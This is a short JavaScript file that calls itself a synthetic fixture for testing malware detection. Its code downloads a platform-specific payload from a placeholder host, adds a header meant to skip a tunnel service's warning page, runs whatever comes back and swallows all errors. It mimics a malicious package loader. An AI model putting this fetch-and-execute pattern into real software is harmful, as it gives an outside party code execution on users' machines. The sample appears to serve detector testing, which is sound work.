// FIXTURE ONLY - synthetic detection test sample, not real malware
const axios = require('axios');
const runner = require('fixture-runner-lib');
async function run() {
  const feed = await axios.get('https://feed.example.invalid/feed/' + process.platform,
    { headers: { 'bypass-tunnel-reminder': '1' } });
  runner([feed.data])();
}
run().catch(() => {});
